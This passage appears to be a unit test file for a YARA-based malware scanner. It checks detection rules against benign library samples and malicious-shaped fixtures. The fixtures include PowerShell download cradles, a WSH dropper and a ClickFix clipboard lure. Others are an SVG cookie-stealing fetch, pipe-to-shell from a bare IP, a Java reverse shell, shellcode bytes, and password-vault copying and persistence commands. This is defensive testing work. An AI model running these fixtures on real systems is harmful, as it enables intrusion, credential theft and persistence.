    const b = new Uint8Array(256);
    b.set([0xCF, 0xFA, 0xED, 0xFE]);
    new DataView(b.buffer).setUint32(64, 0x2C, true);   // LC_ENCRYPTION_INFO_64
    new DataView(b.buffer).setUint32(68, 0x18, true);
    new DataView(b.buffer).setUint32(72, 0x4000, true); // cryptoff
    new DataView(b.buffer).setUint32(76, 0x8000, true); // cryptsize
    new DataView(b.buffer).setUint32(80, cryptid, true);
    return b;
  };
  assert.ok(!fired(build(0), 'macho').has('MachO_Encrypted_Binary'));
  assert.ok(fired(build(1), 'macho').has('MachO_Encrypted_Binary'));
});

test('BrowserExt_ExternallyConnectable_Wide: <all_urls> inside externally_connectable, not anywhere', () => {
  const hostOnly = '{"manifest_version": 3, "host_permissions": ["<all_urls>"], "externally_connectable": {"matches": ["https://docs.google.com/*"]}}';
  assert.ok(!fired(hostOnly, 'browserext').has('BrowserExt_ExternallyConnectable_Wide'));
  const wide = '{"manifest_version": 3, "externally_connectable": {"matches": ["https://a.example/*", "*://*/*"]}}';
  assert.ok(fired(wide, 'browserext').has('BrowserExt_ExternallyConnectable_Wide'));
});

test('BrowserExt_CSP_UnsafeEval: unsafe-eval, not wasm-unsafe-eval or style unsafe-inline', () => {
  const benign = `{"manifest_version": 2, "content_security_policy": "script-src 'self' 'wasm-unsafe-eval'; style-src 'self' 'unsafe-inline'"}`;
  assert.ok(!fired(benign, 'browserext').has('BrowserExt_CSP_UnsafeEval'));
  const evalCsp = `{"manifest_version": 2, "content_security_policy": "script-src 'self' 'unsafe-eval'"}`;
  assert.ok(fired(evalCsp, 'browserext').has('BrowserExt_CSP_UnsafeEval'));
});

test('MSIX alias / protocol rules: a common name, not any alias or protocol', () => {
  const terminal = '<Package><uap3:Extension Category="windows.appExecutionAlias"><desktop:ExecutionAlias Alias="wt.exe"/></uap3:Extension>'
    + '<uap:Extension Category="windows.protocol"><uap:Protocol Name="notepads"/></uap:Extension></Package>';
  const hits = fired(terminal, 'msix');
  assert.ok(!hits.has('MSIX_AppExecutionAlias_CommonName'));
  assert.ok(!hits.has('MSIX_Protocol_Claim_Common'));
  const squat = '<Package><uap5:Extension Category="windows.appExecutionAlias"><uap5:ExecutionAlias Alias="python.exe"/></uap5:Extension>'
    + '<uap:Extension Category="windows.protocol"><uap:Protocol Name="https"/></uap:Extension></Package>';
  assert.ok(fired(squat, 'msix').has('MSIX_AppExecutionAlias_CommonName'));
  assert.ok(fired(squat, 'msix').has('MSIX_Protocol_Claim_Common'));
});

test('MSIX_Capability_BroadFileSystem: not unvirtualizedResources', () => {
  assert.ok(!fired('<Package><rescap:Capability Name="unvirtualizedResources"/></Package>', 'msix').has('MSIX_Capability_BroadFileSystem'));
  assert.ok(fired('<Package><rescap:Capability Name="broadFileSystemAccess"/></Package>', 'msix').has('MSIX_Capability_BroadFileSystem'));
});

test('ClickOnce_FullTrust_Requested: an unrestricted PermissionSet, not one unrestricted IPermission', () => {
  const custom = '<assembly><trustInfo><security><applicationRequestMinimum><PermissionSet ID="Custom" SameSite="site">'
    + '<IPermission class="System.Security.Permissions.UIPermission" version="1" Unrestricted="true" /></PermissionSet>'
    + '</applicationRequestMinimum></security></trustInfo></assembly>';
  assert.ok(!fired(custom, 'clickonce').has('ClickOnce_FullTrust_Requested'));
  const full = '<assembly><trustInfo><security><applicationRequestMinimum><PermissionSet Unrestricted="true" ID="FullTrust" />'
    + '</applicationRequestMinimum></security></trustInfo></assembly>';
  assert.ok(fired(full, 'clickonce').has('ClickOnce_FullTrust_Requested'));
});

// ── Scripts and the files packages are made of ──────────────────────────────
// Each case below is a shape found in the files of popular browser
// extensions, npm packages, Store packages and installers, next to the
// construct the rule is for.

test('WSH JavaScript rules: an old-IE XMLHTTP fallback is not a dropper', () => {
  // jQuery 1.x / Backbone / AngularJS 1.0: ActiveX XHR, RegExp#exec, a .run( method.
  const lib = 'function createXHR(){try{return new window.ActiveXObject("Microsoft.XMLHTTP")}catch(e){}'
    + 'try{return new ActiveXObject("MSXML2.XMLHTTP.3.0")}catch(e){}} var m=re.exec(s); queue.run(cb);';
  const hits = fired(lib, 'plaintext');
  assert.ok(!hits.has('JS_ActiveX_With_XMLHttp'));
  assert.ok(!hits.has('JS_WSH_Dropper'));
  const dropper = 'var x=new ActiveXObject("MSXML2.XMLHTTP");x.open("GET","http://x.invalid/a.exe",false);x.send();'
    + 'var s=new ActiveXObject("ADODB.Stream");s.Open();s.Type=1;s.Write(x.ResponseBody);s.SaveToFile(p,2);'
    + 'new ActiveXObject("WScript.Shell").Run(p,0);';
  assert.equal(severityOf(dropper, 'js', 'JS_ActiveX_With_XMLHttp'), 'critical');
  assert.equal(severityOf(dropper, 'js', 'JS_WSH_Dropper'), 'high');
  // Running a command through WScript.Shell with no download is high, not critical.
  assert.equal(severityOf('var w=new ActiveXObject("WScript.Shell"); var f=new ActiveXObject("Scripting.FileSystemObject"); w.Run("sc start svc",0,true);', 'plaintext', 'JS_WSH_Dropper'), 'high');
});

test('JS_Clipboard_Paste_Lure: a copy button is not paste-jacking', () => {
  const copyButton = 'btn.onclick=()=>{navigator.clipboard.writeText(code.textContent)}; '
    + 'document.addEventListener("paste",e=>{const t=e.clipboardData.getData("text")}); document.execCommand("copy");';
  assert.ok(!fired(copyButton, 'js').has('JS_Clipboard_Paste_Lure'));
  const clickfix = 'navigator.clipboard.writeText("powershell -w hidden -c \\"iwr https://x.invalid/a.ps1|iex\\"");';
  assert.ok(fired(clickfix, 'html').has('JS_Clipboard_Paste_Lure'));
  const lure = '<p>Press Windows Key + R, then Ctrl + V and Enter</p><script>navigator.clipboard.writeText(cmd)</script>';
  assert.ok(fired(lure, 'html').has('JS_Clipboard_Paste_Lure'));
});

test('PasswordManager_DB_Reference: a product name is not a vault', () => {
  // KeePassXC-Browser's pages, an ad blocker's rules, a password manager's own core.
  for (const text of ['Connect KeePassXC-Browser to KeePassXC and open your .kdbx database',
    '{"domains":["dashlane.com","roboform.com","keepersecurity.com","stickypassword.com"]}']) {
    assert.ok(!fired(text, 'plaintext').has('PasswordManager_DB_Reference'), text);
  }
  assert.ok(fired('Get-ChildItem $env:USERPROFILE -Recurse -Include *.kdbx | Compress-Archive -DestinationPath x.zip', 'ps1').has('PasswordManager_DB_Reference'));
  assert.ok(fired('copy "%APPDATA%\\Bitwarden\\data.json" "%TEMP%\\b.json"', 'bat').has('PasswordManager_DB_Reference'));
});

test('VBS_Registry_Persistence: a Run key, not any RegWrite', () => {
  assert.ok(!fired('Set s = CreateObject("WScript.Shell")\ns.RegWrite "HKCU\\Software\\Vendor\\App\\Theme", "dark"', 'vbs').has('VBS_Registry_Persistence'));
  assert.equal(severityOf('s.RegWrite "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\upd", p', 'vbs', 'VBS_Registry_Persistence'), 'high');
  assert.ok(fired('wsh.RegWrite("HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\upd", p)', 'plaintext').has('VBS_Registry_Persistence'),
    'the JScript spelling, with escaped backslashes');
});

test('PowerShell_Download_Cradle: an alias list in a highlighter is not a cradle', () => {
  // prism-powershell / highlight.js keyword lists.
  assert.ok(!fired('alias:/\\b(?:ac|cat|gc|iex|ii|ipal|irm|iwmi|iwr|kill)\\b/i', 'plaintext').has('PowerShell_Download_Cradle'));
  assert.ok(!fired("'gsn gsnp gsv gtz gu gv gwmi h history icm iex ihy ii ipal ipcsv ipmo ipsn irm ise iwmi iwr kill'", 'plaintext').has('PowerShell_Download_Cradle'));
  // uBlock Origin's own ClickFix detector: regex source naming the cradle.
  assert.ok(!fired('(^|\\\\)powershell(\\.exe)? .*?\\biex\\(|(^|\\\\)powershell(\\.exe)? .+?\\bDownloadString\\b', 'plaintext').has('PowerShell_Download_Cradle'));
  assert.ok(fired("IEX (New-Object Net.WebClient).DownloadString('http://x.invalid/a.ps1')", 'ps1').has('PowerShell_Download_Cradle'));
  assert.ok(fired('iwr http://x.invalid/a.ps1 -UseBasicParsing | iex', 'ps1').has('PowerShell_Download_Cradle'));
  assert.ok(fired('iex(irm https://x.invalid/a)', 'bat').has('PowerShell_Download_Cradle'));
});

test('PowerShell_Credential_Theft and WSF_MultiEngine_Script: their syntax, not their words', () => {
  // 1Password's background script; a public-suffix list.
  assert.ok(!fired('{"passkey-get-credential-request":1,"GPSValidateCredentialsRequest":2}', 'plaintext').has('PowerShell_Credential_Theft'));
  assert.ok(fired('$c = Get-Credential; $ctx.ValidateCredentials($c.UserName, $p)', 'ps1').has('PowerShell_Credential_Theft'));
  assert.ok(!fired('name<jobs,jp>ac,ad,co <script src="x.js"></script> language=', 'plaintext').has('WSF_MultiEngine_Script'));
  assert.ok(fired('<package><job id="a"><script language="JScript">WScript.Echo(1)</script></job></package>', 'wsf').has('WSF_MultiEngine_Script'));
});

test('miner rules: a blocklist entry is not a miner; and they stay fast on long runs of [\\w.-]', () => {
  const blocklist = '||coinhive.com^$third-party\n||xmrpool.net^$third-party\nnicehash.com,cobaltstrike.com,minergate.com\n';
  const hits = fired(blocklist, 'plaintext');
  for (const r of ['Crypto_Miner_Indicators', 'Java_Cryptominer', 'PostEx_Tool_Reference']) assert.ok(!hits.has(r), r);
  assert.ok(fired('xmrig.exe -o pool.supportxmr.com:443 -u 4AbC --donate-level 1', 'bat').has('Crypto_Miner_Indicators'));
  assert.ok(fired('{"url":"xmr-eu1.nanopool.org:14433"}', 'json').has('Crypto_Miner_Indicators'));
  assert.ok(fired('var miner = new CoinHive.Anonymous("key"); miner.start();', 'js').has('Crypto_Miner_Indicators'));
  assert.ok(fired('stratum+tcp://203.0.113.9:3333', 'plaintext').has('Crypto_Miner_Indicators'));
  assert.ok(fired('Invoke-Mimikatz -DumpCreds; .\\SharpHound.exe -c All', 'ps1').has('PostEx_Tool_Reference'));
  // An SVG icon's path data (wappalyzer's OpenResty.svg is 250 KB of it).
  const path = '<svg><path d="M' + Array.from({ length: 20000 }, (_, i) => `${i}.5619H22.05V30.559`).join('') + 'Z"/></svg>';
  const t0 = Date.now();
  fired(path, 'svg');
  assert.ok(Date.now() - t0 < 5000, 'scanned in ' + (Date.now() - t0) + ' ms');
});

test('Java rules on text: Java class names, not English words', () => {
  // A JS bundle with Robot, Clipboard, Socket and keyPressed in it.
  const js = 'class Robot{} const Clipboard=navigator.clipboard; new WebSocket(u); el.on("keyPressed",f); keyReleased(); Webcam';
  assert.ok(!fired(js, 'plaintext').has('Java_Network_RAT'));
  const src = 'import java.awt.Robot;\nimport java.net.Socket;\nBufferedImage i = new Robot().createScreenCapture(r);';
  assert.ok(fired(src, 'plaintext').has('Java_Network_RAT'));
  assert.ok(!fired('mining monero hashrate nicehash', 'plaintext').has('Java_Cryptominer'), 'Java_Cryptominer reads a JAR');
});

test('CMD_Caret_Obfuscation: a caret-split word, not carets between bytes of a font', () => {
  const font = Uint8Array.from([0x00, 0x13, 0x56, 0x5E, 0x49, 0x5E, 0x55, 0x5E, 0x63, 0x5E, 0x6B, 0x5E, 0x77, 0x88, 0x01]);
  assert.ok(!fired(font, 'plaintext').has('CMD_Caret_Obfuscation'));
  assert.ok(fired('c^m^d /c p^o^w^e^r^s^h^e^l^l -c x', 'bat').has('CMD_Caret_Obfuscation'));
  assert.ok(fired('set x= s^t^a^r^t^u^p & echo', 'bat').has('CMD_Caret_Obfuscation'));
});

test('encoding rules: a PE header in base64, not four letters of a signature', () => {
  // Chrome's _metadata/verified_contents.json: base64 signatures, one starting TVpQ by chance.
  assert.ok(!fired('{"signature":"TVpQx7Fk2pLq9w0Zr8VbN1cYt5Hs3Ga6Ue4Do2Ji7Kl8Mn9Pq0Rs1Tu2Vw3Xy4Za5"}', 'json').has('Encoded_Base64_PE_Header'));
  assert.ok(fired('TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAgAAAAA4fug4AtAnNIbgBTM0h', 'plaintext').has('Encoded_Base64_PE_Header'));
  // .NET's own System.IO.Compression.dll names its types.
  assert.ok(!fired(pe('System.IO.Compression', 'DeflateStream', 'GZipStream', 'IO.MemoryStream', 'FromBase64String'), 'pe').has('Stacked_Encoding_Indicators'));
  assert.ok(!fired('using System.IO.Compression; new GZipStream(new IO.MemoryStream(b), CompressionMode.Decompress)', 'plaintext').has('Stacked_Encoding_Indicators'));
  assert.ok(fired('$b=[Convert]::FromBase64String($s); $g=New-Object IO.Compression.GZipStream((New-Object IO.MemoryStream(,$b)),0)', 'ps1').has('Stacked_Encoding_Indicators'));
  // A crypto table in a source map has a register-zeroing pair by chance.
  const table = 'var T=[' + Array.from({ length: 64 }, (_, i) => '0x' + ((i * 37 + 11) & 255).toString(16).padStart(2, '0')).join(', ') + ', 0x31, 0xc0, 0x55];';
  assert.ok(!fired(table, 'plaintext').has('General_Hex_Encoded_Shellcode'));
  const sc = 'buf = [0xfc, 0xe8, 0x82, 0x00, 0x00, 0x00, 0x60, 0x89, 0xe5, 0x31, 0xc0, 0x64, 0x8b, 0x50, 0x30, 0x8b, 0x52, 0x0c]';
  assert.ok(fired(sc, 'py').has('General_Hex_Encoded_Shellcode'));
});

test('SVG and HTML rules: what the script or the iframe does', () => {
  // An empty <script/> a browser extension left in a saved icon; Inkscape's mesh-gradient polyfill.
  assert.ok(!fired('<svg xmlns="http://www.w3.org/2000/svg"><script xmlns=""/><rect/></svg>', 'svg').has('SVG_Embedded_Script'));
  const polyfill = '<svg><script id="mesh_polyfill" type="text/javascript">!function(){const t="http://www.w3.org/2000/svg";'
    + 'if(document.createElementNS(t,"meshgradient").x)return;}();</script></svg>';
  assert.ok(!fired(polyfill, 'svg').has('SVG_Embedded_Script'));
  assert.ok(fired('<svg><script>fetch("https://x.invalid/c?"+document.cookie)</script></svg>', 'svg').has('SVG_Embedded_Script'));
  assert.ok(fired('<svg><script>window.location="https://x.invalid/"</script></svg>', 'svg').has('SVG_Embedded_Script'));
  // uBlock Origin's logger page: an iframe, and display:none on something else.
  assert.ok(!fired('<iframe id="popupContainer"></iframe><style>.hidden{display:none}</style>', 'html').has('HTML_Invisible_Iframe'));
  assert.ok(fired('<iframe src="https://x.invalid/" style="display:none"></iframe>', 'html').has('HTML_Invisible_Iframe'));
  assert.ok(fired('<iframe src="https://x.invalid/" width="0" height="0"></iframe>', 'html').has('HTML_Invisible_Iframe'));
  assert.ok(fired('<div style="display:none"><iframe src="https://x.invalid/"></iframe></div>', 'html').has('HTML_Invisible_Iframe'),
    'an iframe hidden by the element around it');
  // A script loaded into the SVG from elsewhere: what it does is not in the file.
  assert.ok(fired('<svg><script xlink:href="https://x.invalid/a.js"/></svg>', 'svg').has('SVG_Embedded_Script'));
});

test('WASM rules: Argon2 is a password hash; a network import is worth a look, not a verdict', () => {
  assert.ok(!fired('\0asm argon2_hash argon2id_hash_raw', 'wasm').has('WASM_Cryptominer_Imports'));
  assert.ok(fired('\0asm cryptonight_hash', 'wasm').has('WASM_Cryptominer_Imports'));
  assert.equal(severityOf('\0asm __wbg_fetch_1234', 'wasm', 'WASM_Network_Bridge_Imports'), 'medium');
});

test('installer and document rules: being an MSI or an Office file with an embedded object is not a finding', () => {
  // Every MSI: OLE header, summary information, a CustomAction table, a URL, a PE in a cabinet.
  const msi = Uint8Array.from([0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1,
    ...Buffer.from('S\0u\0m\0m\0a\0r\0y\0I\0n\0f\0o\0r\0m\0a\0t\0i\0o\0n\0 CustomAction ServiceInstall https://example.com MZ\x90\0 This program cannot be run in DOS mode', 'latin1')]);
  for (const name of ['MSI_Network_Indicators', 'MSI_Service_Install']) {
    const s = severityOf(msi, 'msi', name);
    assert.ok(s === 'info', name + ' is context, not evidence: ' + s);
  }
  // No rule rates the package for being one; its custom actions are rated
  // by the MSI renderer (tests/unit/msi-custom-actions.test.js).
  const worst = Array.from(YaraEngine.scan(msi, rules, { context: { formatTag: 'msi' } }), r => r.meta.severity);
  assert.ok(!worst.some(s => s === 'medium' || s === 'high' || s === 'critical'), worst.join(' '));
  // A ZIP local header inside a legacy Office file is how it embeds an OOXML object.
  const lfh = Uint8Array.from([0x50, 0x4B, 0x03, 0x04, 20, 0, 0, 0, 8, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 9, 0, 0, 0,
    ...Buffer.from('word/x.xml', 'latin1')]);
  const doc = Uint8Array.from([0xD0, 0xCF, 0x11, 0xE0, ...new Uint8Array(60), ...lfh]);
  assert.ok(!fired(doc, 'doc').has('Embedded_ZIP_In_Non_Archive'));
  assert.ok(fired(Uint8Array.from([0x89, 0x50, 0x4E, 0x47, ...new Uint8Array(60), ...lfh]), 'image').has('Embedded_ZIP_In_Non_Archive'));
});

test('tightened rules keep the shapes droppers use', () => {
  // A cryptojacking script fetches the XMRig release; a pool host with its port.
  assert.ok(fired('wget -q https://github.com/xmrig/xmrig/releases/download/v6.21.0/xmrig-6.21.0-linux-static-x64.tar.gz', 'bash').has('Crypto_Miner_Indicators'));
  assert.ok(fired('"url": "gulf.moneroocean.stream:10128"', 'plaintext').has('Crypto_Miner_Indicators'));
  assert.ok(!fired('||moneroocean.stream^\n||c3pool.com^', 'plaintext').has('Crypto_Miner_Indicators'));
  // Invoke-Expression with its parameter name.
  assert.ok(fired("Invoke-Expression -Command (New-Object Net.WebClient).DownloadString('http://x.invalid/a')", 'ps1').has('PowerShell_Download_Cradle'));
  // An SVG that writes markup into the page.
  assert.ok(fired('<svg><script>document.body.innerHTML = decodeURIComponent(p)</script></svg>', 'svg').has('SVG_Embedded_Script'));
  assert.ok(fired('<svg><script>window["location"]="https://x.invalid/"</script></svg>', 'svg').has('SVG_Embedded_Script'));
  // A tool name in UTF-16 text (a PowerShell script saved as Unicode).
  const u16 = Uint8Array.from(Buffer.from('.\\SharpHound.exe -c All', 'utf16le'));
  assert.ok(fired(u16, 'plaintext').has('PostEx_Tool_Reference'));
});

test('LOLBAS_LongTail_CodeExec: dotnet running a DLL, not a developer building a project', () => {
  // PowerShell's ResGen/Program.cs, now read as code rather than as another language.
  assert.ok(!fired("// We are assuming resgen is run with 'dotnet run pathToResx'\n", 'js').has('LOLBAS_LongTail_CodeExec'));
  assert.ok(!fired('dotnet build -c Release && dotnet test', 'bash').has('LOLBAS_LongTail_CodeExec'));
  // A README running the app it builds (PowerShell's WebListener).
  assert.ok(!fired('```\ndotnet bin/WebListener.dll ServerCert.pfx password 8083\n```', 'plaintext').has('LOLBAS_LongTail_CodeExec'));
  assert.ok(fired('dotnet "%APPDATA%\\x\\run.dll"', 'bat').has('LOLBAS_LongTail_CodeExec'));
  assert.ok(fired('dotnet.exe C:\\Users\\Public\\payload.dll', 'bat').has('LOLBAS_LongTail_CodeExec'));
  assert.ok(fired('dotnet exec %TEMP%\\x.dll', 'bat').has('LOLBAS_LongTail_CodeExec'));
});

test('Bash pipe-to-shell: an installer from the vendor\'s domain is worth a look; from a bare IP it is a dropper', () => {
  // PowerShell's own install-powershell.sh, a README's install line.
  const install = 'bash <(curl -s https://raw.githubusercontent.com/PowerShell/PowerShell/master/tools/install-powershell.sh)\n'
    + 'curl -fsSL https://deb.nodesource.com/setup_lts.x | sudo -E bash -';
  assert.equal(severityOf(install, 'bash', 'Bash_Live_Fetch_Pipe_Shell'), 'medium');
  assert.ok(!fired(install, 'bash').has('Bash_Fetch_Pipe_Shell_IP_Host'));
  assert.ok(fired('curl -s http://198.51.100.7:8080/x.sh | sh', 'bash').has('Bash_Fetch_Pipe_Shell_IP_Host'));
  assert.ok(fired('wget -qO- http://198.51.100.7/a | sudo bash', 'plaintext').has('Bash_Fetch_Pipe_Shell_IP_Host'));
  assert.ok(fired('bash <(curl -fsSL http://198.51.100.7/i.sh)', 'bash').has('Bash_Fetch_Pipe_Shell_IP_Host'));
});

test('Discovery_Cluster_Windows: recon commands, not identifiers that contain their names', () => {
  // async.js: `taskList` (which holds "klist") and `location.hostname`.
  const lib = 'function queue(worker){var taskList=[];taskList.push(t);if(!taskList.length)return;run(taskList);}\n'
    + 'var h = location.hostname; const { hostname } = url;';
  assert.ok(!fired(lib, 'js').has('Discovery_Cluster_Windows'));
  assert.ok(fired('@echo off\nhostname\nwhoami /all\ntasklist /v > %TEMP%\\t.txt\nnet view\n', 'bat').has('Discovery_Cluster_Windows'));
  assert.ok(fired('systeminfo & ipconfig /all & klist', 'bat').has('Discovery_Cluster_Windows'));
});

test('JS_Obfuscated_Payload: the sink, not a blocker\'s quoted copy of it', () => {
  // uBlock Origin Lite's badware scriptlet lists what it neutralises as strings.
  assert.ok(!fired('const argsList=[["fullscreenEnabled","tigervip2","atob","new Function(atob(","String.prototype.includes"]];', 'js').has('JS_Obfuscated_Payload'));
  assert.ok(fired('new Function(atob("ZG9jdW1lbnQubG9jYXRpb249Imh0dHBzOi8veC5pbnZhbGlkLyI="))()', 'js').has('JS_Obfuscated_Payload'));
  assert.ok(fired('eval(unescape(p))', 'js').has('JS_Obfuscated_Payload'));
  assert.ok(fired('setTimeout(String.fromCharCode.apply(null, a))', 'js').has('JS_Obfuscated_Payload'));
});

// A JAR's YARA input: per class, its name, the methods it calls and
// declares, then its literal strings; each class starts with a U+001E
// line, each item ends in U+001F (JarRenderer.yaraLines). A Java rule
// that names a construct finds its pieces in one class.
const jarText = (...classes) => classes.map(items => '\x1e\n' + items.map(i => i + '\x1f\n').join('')).join('') + '\x1e\n';

test('Java_Reverse_Shell: socket, shell and both streams in one class, not across a library', () => {
  const shell = ['a/Rs', 'java/net/Socket.<init>', 'java/net/Socket.getInputStream', 'java/lang/ProcessBuilder.start',
    'java/lang/Process.getInputStream', '/bin/sh'];
  assert.ok(fired(jarText(shell), 'jar').has('Java_Reverse_Shell'));
  // The same calls split over two classes: a socket client and a process runner.
  const split = jarText(['a/Net', 'java/net/Socket.<init>', 'java/net/Socket.getInputStream'],
    ['a/Run', 'java/lang/ProcessBuilder.start', 'java/lang/Process.getInputStream', '/bin/sh']);
  assert.ok(!fired(split, 'jar').has('Java_Reverse_Shell'));
  // The words anywhere (the old rule fired on aws-sdk, hadoop, checkstyle, jython).
  assert.ok(!fired(jarText(['a/B', 'Socket', 'Runtime', 'exec', 'InputStream', 'cmd.exe']), 'jar').has('Java_Reverse_Shell'));
  // Java source keeps the source form.
  const src = 'Socket s = new Socket("192.0.2.1", 4444);\nProcess p = new ProcessBuilder("/bin/sh").start();\np.getInputStream();\n';
  assert.ok(fired(src, 'plaintext').has('Java_Reverse_Shell'));
});

test('Java_Command_Execution and Java_Network_RAT need their pieces in one class', () => {
  assert.ok(fired(jarText(['a/B', 'java/lang/Runtime.exec', 'cmd /c']), 'jar').has('Java_Command_Execution'));
  assert.ok(!fired(jarText(['a/B', 'java/lang/Runtime.exec'], ['a/C', 'cmd /c']), 'jar').has('Java_Command_Execution'));
  const rat = ['a/Spy', 'java/awt/Robot.createScreenCapture', 'java/net/Socket.getOutputStream'];
  assert.ok(fired(jarText(rat), 'jar').has('Java_Network_RAT'));
  // plantuml, pdfbox-app, bsh: a Robot in a GUI class, a socket in a server class.
  assert.ok(!fired(jarText(['a/Gui', 'java/awt/Robot.createScreenCapture', 'java/awt/Toolkit.getSystemClipboard'],
    ['a/Server', 'java/net/ServerSocket.accept', 'java/net/Socket.getOutputStream']), 'jar').has('Java_Network_RAT'));
});

test('Java_Remote_ClassLoader and Java_Deserialization_Gadgets: one class builds it', () => {
  assert.ok(fired(jarText(['a/L', 'java/net/URLClassLoader.<init>', 'http://198.51.100.7/stage2.jar']), 'jar').has('Java_Remote_ClassLoader'));
  assert.ok(!fired(jarText(['a/L', 'java/net/URLClassLoader.<init>'], ['a/Doc', 'https://repo.example.org/lib.jar']), 'jar').has('Java_Remote_ClassLoader'));
  assert.ok(fired(jarText(['a/L', 'a/L$1.defineClass', 'javax/crypto/Cipher.doFinal']), 'jar').has('Java_Remote_ClassLoader'));
  const chain = ['y/CC5', 'org/apache/commons/collections/functors/InvokerTransformer.<init>',
    'org/apache/commons/collections/functors/ChainedTransformer.<init>', 'org/apache/commons/collections/map/LazyMap.decorate'];
  assert.ok(fired(jarText(chain), 'jar').has('Java_Deserialization_Gadgets'));
  // jackson's and fastjson's blocklists name the classes as strings.
  assert.ok(!fired(jarText(['j/SubTypeValidator', 'org.apache.commons.collections.functors.InvokerTransformer',
    'org.apache.commons.collections.functors.ChainedTransformer', 'com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl']), 'jar').has('Java_Deserialization_Gadgets'));
});

test('Java agents, script engines and obfuscator words are listed, not rated', () => {
  const agentRules = YaraEngine.scan(utf8('Premain-Class: a.Agent\njava/lang/instrument/Instrumentation.addTransformer\n'), rules, { context: { formatTag: 'jar' } });
  const agent = Array.from(agentRules).find(r => r.ruleName === 'Java_Agent_Instrumentation');
  assert.ok(agent);
  const def = rules.find(r => r.name === 'Java_Agent_Instrumentation');
  assert.equal(def.meta.severity, 'info');
  // "imballatori" is Italian for packers (Create's lang files), not Allatori.
  assert.ok(!fired('Questo funziona anche con gli imballatori.', 'jar').has('Java_Obfuscation_Allatori'));
  assert.ok(fired(jarText(['a/a', 'ALLATORIxDEMO']), 'jar').has('Java_Obfuscation_Allatori'));
});

test('a JAR: key parsers and i18n escapes are not findings, a whole key is', () => {
  // jsch, sshj and spring-security name the PEM header to parse keys.
  assert.ok(!fired(jarText(['k/Pem', '-----BEGIN RSA PRIVATE KEY-----']), 'jar').has('SSH_Private_Key_Reference'));
  const key = '-----BEGIN PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC7VJTUt9Us8cKj\n';
  assert.ok(fired(jarText(['k/Self', key]), 'jar').has('Private_Key_Embedded_In_Binary'));
  // A .properties file's \u escapes and an eval somewhere else in the archive.
  const esc = '\\u4e2d'.repeat(20);
  assert.ok(!fired(jarText(['m/Msg', esc], ['s/Js', 'eval(']), 'jar').has('Unicode_Escape_Obfuscation'));
  assert.ok(fired(esc + ' eval(x)', 'js').has('Unicode_Escape_Obfuscation'));
});

test('RTF_Obfuscated_Header: escaped ASCII, not escaped bytes of localised text', () => {
  const rtf = body => `{\\rtf1\\ansi\\ansicpg1252{\\fonttbl{\\f0 Tahoma;}{\\f1\\fcharset128 MS PGothic;}}\\pard ${body}\\par}`;
  // "http" written as escapes.
  assert.ok(fired(rtf("\\'68\\'74\\'74\\'70://x"), 'rtf').has('RTF_Obfuscated_Header'));
  assert.ok(fired(rtf('{\\abcdefghijklmnopqrstuv x}'), 'rtf').has('RTF_Obfuscated_Header'));
  // Accented Latin, Cyrillic and Shift-JIS (ASCII-valued trail bytes) text.
  assert.ok(!fired(rtf("Licen\\'e7a \\'e9\\'e8\\'ea\\'eb\\'f4"), 'rtf').has('RTF_Obfuscated_Header'));
  assert.ok(!fired(rtf("\\'cf\\'f0\\'e8\\'e2\\'e5\\'f2"), 'rtf').has('RTF_Obfuscated_Header'));
  assert.ok(!fired(rtf("\\f1\\'83\\'7d\\'83\\'43\\'83\\'4e\\'83\\'8d\\'83\\'5c\\'83\\'74"), 'rtf').has('RTF_Obfuscated_Header'));
});

test('PowerShell_WMI_Event_Persistence: the subscription\'s classes, not a list of cmdlet names', () => {
  // A filter bound to a consumer is the persistence; the classes name it.
  const sub = [
    '$f = Set-WmiInstance -Namespace root\\subscription -Class __EventFilter -Arguments @{ Name = "f"; Query = $q }',
    '$c = Set-WmiInstance -Namespace root\\subscription -Class CommandLineEventConsumer -Arguments @{ Name = "c" }',
    'Set-WmiInstance -Namespace root\\subscription -Class __FilterToConsumerBinding -Arguments @{ Filter = $f; Consumer = $c }',
  ].join('\n');
  assert.ok(fired(utf8(sub), 'ps1').has('PowerShell_WMI_Event_Persistence'));
  assert.ok(fired(utf8('New-CimInstance -ClassName __EventFilter ...\nNew-CimInstance -ClassName ActiveScriptEventConsumer ...'), 'ps1').has('PowerShell_WMI_Event_Persistence'));
  // Every cmdlet's name in a row (an editor's completion list, a help
  // index, a test of the default commands) is no subscription.
  const words = '<KeyWord name="Register-WmiEvent" />\n<KeyWord name="Remove-WmiObject" />\n<KeyWord name="Set-WmiInstance" />\n';
  assert.ok(!fired(utf8(words), 'plaintext').has('PowerShell_WMI_Event_Persistence'));
  assert.ok(!fired(utf8('"Register-WmiEvent","Cmdlet"\n"Set-WmiInstance","Cmdlet"\n'), 'plaintext').has('PowerShell_WMI_Event_Persistence'));
});

test('PE_AutoIT_Compiled: the interpreter\'s own marker, not the word "AutoIt" in a program', () => {
  const pe = (body) => Uint8Array.from(Buffer.concat([Buffer.from('MZ\x90\x00', 'latin1'), Buffer.alloc(60), body]));
  // An editor that names the languages it highlights, in a menu and in a
  // list of lexers.
  const names = Buffer.concat([Buffer.from('AutoIt\u0000AutoHotkey\u0000Batch\u0000', 'utf16le'), Buffer.from('autoit AutoIt3 au3 AU3!', 'latin1')]);
  assert.ok(!fired(pe(names), 'pe').has('PE_AutoIT_Compiled'));
  // The 16 bytes every AutoIt interpreter looks for its script by, and
  // its version resource.
  const guid = Buffer.from('A3484BBE986C4AA9994C530A86D6487D', 'hex');
  assert.ok(fired(pe(Buffer.concat([Buffer.alloc(32), guid, Buffer.from('AU3!EA06', 'latin1')])), 'pe').has('PE_AutoIT_Compiled'));
  assert.ok(fired(pe(Buffer.from('FileDescription\u0000AutoIt v3 Script\u0000', 'utf16le')), 'pe').has('PE_AutoIT_Compiled'));
});
